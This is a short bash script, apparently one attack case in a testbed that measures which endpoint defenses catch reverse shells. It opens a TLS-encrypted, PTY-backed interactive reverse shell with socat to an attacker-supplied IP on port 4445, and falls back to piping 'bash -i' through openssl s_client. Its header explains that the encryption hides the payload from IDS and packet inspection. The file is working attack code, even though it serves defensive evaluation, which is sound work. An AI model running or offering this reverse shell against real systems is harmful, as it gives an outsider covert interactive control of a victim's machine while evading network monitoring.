#!/bin/bash
# ============================================================================
# attacks/a4_tls.sh  --  A4: OpenSSL/socat encrypted PTY reverse shell
#
# Uses socat's openssl-connect address to build a fully TLS-encrypted,
# PTY-backed interactive reverse shell back to the listener on port 4445.
# The payload bytes are opaque to any IDS / tcpdump-style inspection; only
# endpoint-based defenses see it:
#   * D1: socket: FD owned by socat in target cgroup -> DETECTED
#   * D2: connect(AF_INET) via strace               -> DETECTED
#   * D3/D4: network denied                         -> BLOCKED
#   * D5: sys_enter_connect tracepoint              -> DETECTED
#
# Usage: a4_tls.sh <ATTACKER_IP>   (port 4445, TLS)
# NOTE: No payload command is hardcoded here; Listener.py injects it.
# ============================================================================
IP="${1:?Usage: a4_tls.sh <ATTACKER_IP>}"
PORT="${2:-4445}"

if command -v socat >/dev/null 2>&1; then
    exec socat \
        "exec:'bash -li',pty,stderr,setsid,sigint,sane" \
        "openssl-connect:${IP}:${PORT},verify=0"
else
    # Fallback: raw openssl s_client driving an interactive bash.
    exec bash -i 2>&1 | openssl s_client -quiet -connect "${IP}:${PORT}" 2>/dev/null
fi
